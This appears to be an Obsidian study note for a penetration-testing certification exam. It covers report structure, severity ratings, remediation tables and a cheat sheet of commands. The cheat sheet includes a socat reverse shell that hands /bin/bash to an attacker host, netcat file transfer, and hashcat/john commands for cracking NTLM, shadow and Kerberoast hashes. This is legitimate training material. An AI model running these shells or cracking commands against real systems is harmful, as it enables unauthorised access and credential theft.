---
tags:
  - cpts
  - methodology
  - reporting
  - cheat-sheet
  - exam-prep
date: "2026-08-16"
status: complete
difficulty: expert
---

# 📝 Phase 9 – Reporting

> [!ABSTRACT] Goal
> Deliver a professional, reproducible report that communicates findings clearly to both technical and non-technical audiences.

---

## 📋 9.1 Reporting Guidelines

### During the Engagement
> [!CHECK] Documentation Checklist
> - [ ] Screenshot EVERY command and output (not just the successful ones)
> - [ ] Record the exact date/time of each finding
> - [ ] Save all tool output to files with `-oN` / `tee`
> - [ ] Capture proof screenshots (`whoami` + `hostname` + `IP` in same screenshot)
> - [ ] Note EVERY step taken even if it failed – it shows methodology
> - [ ] Maintain a running notes file in Obsidian/CherryTree/Notion

### Proof Requirements (OSCP-style)
> [!EXAMPLE] Linux Proof Command
> ```bash
> hostname && whoami && cat /root/proof.txt && ip addr
> # OR
> hostname && id && cat /root/proof.txt && ifconfig
> ```

> [!EXAMPLE] Windows Proof Command
> ```cmd
> hostname & whoami & type C:\Users\Administrator\Desktop\proof.txt & ipconfig
> ```

---

## 🏗️ 9.2 Report Structure

> [!INFO] Executive Summary
> - Overall risk rating (Critical / High / Medium / Low)
> - Number of findings per severity level
> - Most critical finding in business language
> - Recommended immediate actions
> - *Written for non-technical readers (CEO / CISO level)*

> [!INFO] Scope & Methodology
> - IP ranges / domains / applications tested
> - Engagement type (Black / Grey / White box)
> - Testing dates and windows
> - Frameworks used (PTES, OWASP, MITRE ATT&CK)

> [!CHECK] Technical Findings (Per Vulnerability)
> | Field | Content |
> | :--- | :--- |
> | **Title** | Descriptive name (e.g., "Unauthenticated RCE via Apache Log4j") |
> | **Severity** | Critical / High / Medium / Low / Informational |
> | **CVSS Score** | Numerical score + vector |
> | **Affected Host** | IP, hostname, port/service |
> | **Description** | What the vulnerability is and why it exists |
> | **Impact** | What an attacker could do (data breach, ransomware, etc.) |
> | **Proof of Concept** | Steps to reproduce + screenshots |
> | **Remediation** | Specific, actionable fix with references |

> [!CHECK] Severity Ratings
> | Severity | CVSS | Examples |
> | :--- | :--- | :--- |
> | 🔴 **Critical** | 9.0–10.0 | Unauthenticated RCE, Direct DB access, Domain Admin |
> | 🟠 **High** | 7.0–8.9 | Authenticated RCE, SQL injection, LPE to SYSTEM |
> | 🟡 **Medium** | 4.0–6.9 | Stored XSS, IDOR, weak crypto, info disclosure |
> | 🟢 **Low** | 0.1–3.9 | Missing security headers, verbose errors, open ports |
> | 🔵 **Informational**| N/A | Best practice violations, hardening recommendations |

---

## 🛠️ 9.3 Remediation Reference

> [!CHECK] Common Vulnerabilities & Fixes
> | Vulnerability | Remediation |
> | :--- | :--- |
> | **Default credentials** | Enforce password change on first login; implement credential management policy |
> | **Outdated software** | Patch management program; automate vulnerability scanning |
> | **SQLi** | Use parameterised queries / prepared statements; input validation |
> | **XSS** | Output encoding; Content Security Policy (CSP) header |
> | **LFI/RFI** | Whitelist allowed files; disable `allow_url_include`; validate all input |
> | **SSRF** | Whitelist allowed destinations; block internal IP ranges |
> | **Command injection** | Avoid system calls with user input; use allowlisted commands only |
> | **SMB signing disabled** | Enable SMB signing via GPO |
> | **Kerberoasting** | Use long, random passwords for service accounts; tiered admin model |
> | **AS-REP Roasting** | Enable pre-authentication for all accounts |
> | **LLMNR/NBT-NS** | Disable via GPO (Computer Config → Windows Settings → Security → Local Policies) |
> | **NFS no_root_squash** | Set `root_squash` on all NFS exports |
> | **Anonymous FTP/SMB** | Disable anonymous access; enforce authentication |

---

# 📚 Quick Reference Cheat Sheet

## 🔓 Password Cracking

> [!EXAMPLE] Identify Hash Type
> ```bash
> hash-identifier <hash>
> hashid <hash>
> name-that-hash -t <hash>
> ```

> [!CHECK] Common Hashcat Modes
> ```bash
> hashcat -m 0    # MD5
> hashcat -m 100  # SHA1
> hashcat -m 500  # MD5crypt ($1$)
> hashcat -m 1000 # NTLM
> hashcat -m 1800 # sha512crypt ($6$) – Linux /etc/shadow
> hashcat -m 3200 # bcrypt
> hashcat -m 5600 # NTLMv2 (Responder captures)
> hashcat -m 13100 # Kerberoast (TGS-REP)
> hashcat -m 18200 # AS-REP Roast (KRB5 AS-REP)
> ```

> [!EXAMPLE] Hashcat & John Execution
> ```bash
> # General hashcat command
> hashcat -m <mode> -a 0 hashes.txt /usr/share/wordlists/rockyou.txt --force
> hashcat -m <mode> -a 3 hashes.txt ?u?l?l?l?d?d?d?d    # Mask attack
> 
> # John the Ripper
> john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
> john --format=NT hashes.txt --wordlist=rockyou.txt
> john --show hashes.txt    # Show cracked passwords
> ```

## 🌐 Netcat & Socat

> [!EXAMPLE] Netcat Operations
> ```bash
> # Listen for connection
> nc -lvnp 4444
> rlwrap nc -lvnp 4444        # With history
> 
> # Connect to host
> nc -nv <IP> 4444
> 
> # File transfer (nc)
> # Receiver:
> nc -lvnp 4444 > received_file
> # Sender:
> nc -nv <IP> 4444 < file_to_send
> ```

> [!EXAMPLE] Socat Encrypted Reverse Shell
> ```bash
> # Attacker:
> socat -d -d OPENSSL-LISTEN:443,cert=server.pem,verify=0,fork STDOUT
> # Target:
> socat OPENSSL:<IP>:443,verify=0 EXEC:/bin/bash
> ```

## 📂 Common Wordlists (Kali / Parrot)

> [!INFO] Essential Wordlist Paths
> ```text
> /usr/share/wordlists/rockyou.txt                  # Passwords (14M)
> /usr/share/seclists/Passwords/darkweb2017-top10000.txt
> /usr/share/seclists/Usernames/Names/names.txt
> /usr/share/seclists/Discovery/Web-Content/common.txt
> /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt
> /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
> /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt
> /usr/share/metasploit-framework/data/wordlists/unix_users.txt
> ```

## 🌍 One-Stop Resources

> [!CHECK] Essential Bookmark List
> | Resource | URL | Best For |
> | :--- | :--- | :--- |
> | **HackTricks** | [book.hacktricks.xyz](https://book.hacktricks.xyz) | Any technique, any service |
> | **GTFOBins** | [gtfobins.github.io](https://gtfobins.github.io) | Linux SUID / sudo privesc |
> | **LOLBAS** | [lolbas-project.github.io](https://lolbas-project.github.io) | Windows living-off-the-land |
> | **RevShells** | [revshells.com](https://www.revshells.com) | Reverse shell generator |
> | **ExploitDB** | [exploit-db.com](https://www.exploit-db.com) | Public exploits |
> | **PayloadsAllTheThings**| [GitHub Repo](https://github.com/swisskyrepo/PayloadsAllTheThings) | Web app payloads |
> | **CyberChef** | [gchq.github.io/CyberChef](https://gchq.github.io/CyberChef) | Encode/decode/transform |
> | **CrackStation** | [crackstation.net](https://crackstation.net) | Online hash lookup |
> | **Wadcoms** | [wadcoms.github.io](https://wadcoms.github.io) | AD attack commands |
> | **MITRE ATT&CK** | [attack.mitre.org](https://attack.mitre.org) | TTP mapping |

---

# 🎯 Exam Day Checklist

## ⏱️ Before Starting

> [!CHECK] Pre-Exam Setup
> - [ ] Read the exam briefing completely
> - [ ] Note all in-scope targets and save to file
> - [ ] Set up your note-taking tool (Obsidian / CherryTree)
> - [ ] Create folder structure: `recon/`, `scans/`, `loot/`, `screenshots/`, `exploits/`
> - [ ] Start screen recording / `tmux` logging
> - [ ] Start a terminal session logger: `script -a exam_$(date +%F).log`
> - [ ] Set up Metasploit handler(s) in background
> - [ ] Have `rockyou.txt`, SecLists, `linpeas`, `winpeas` ready

## 🔄 Methodology Workflow (Per Host)

> [!CHECK] Host Attack Loop
> - [ ] Fast TCP scan → all ports
> - [ ] Service/version scan on discovered ports
> - [ ] UDP scan (top 20)
> - [ ] Web enumeration if HTTP/HTTPS found (`gobuster`, `nikto`, `whatweb`)
> - [ ] SMB enumeration if 445 open (`enum4linux`, `smbmap`, `smbclient`)
> - [ ] Service-specific enum (LDAP, FTP, SSH, SMTP etc.)
> - [ ] Vulnerability research (`searchsploit`, CVE search, Google)
> - [ ] Exploitation attempt (easiest vector first)
> - [ ] After foothold: run `linpeas`/`winpeas` immediately
> - [ ] Capture proof screenshot
> - [ ] Document everything

## 🧠 If You're Stuck

> [!TIP] 10-Step Unstick Protocol
> 1. **Go back to scans** – did you miss a port?
> 2. **Try UDP** – did you scan UDP?
> 3. **Re-read ALL service banners** and version numbers.
> 4. **Try anonymous / default credentials** on every service.
> 5. **Check all web directories** for config files, backups.
> 6. **Try other users' credentials** across all services (credential reuse).
> 7. **Check for internal services** (`netstat` / `ss -tunlp` on compromised host).
> 8. **Look at what changed** – any writable files, cron jobs?
> 9. **Take a break** and come back with fresh eyes.
> 10. **Read HackTricks** for the specific service.

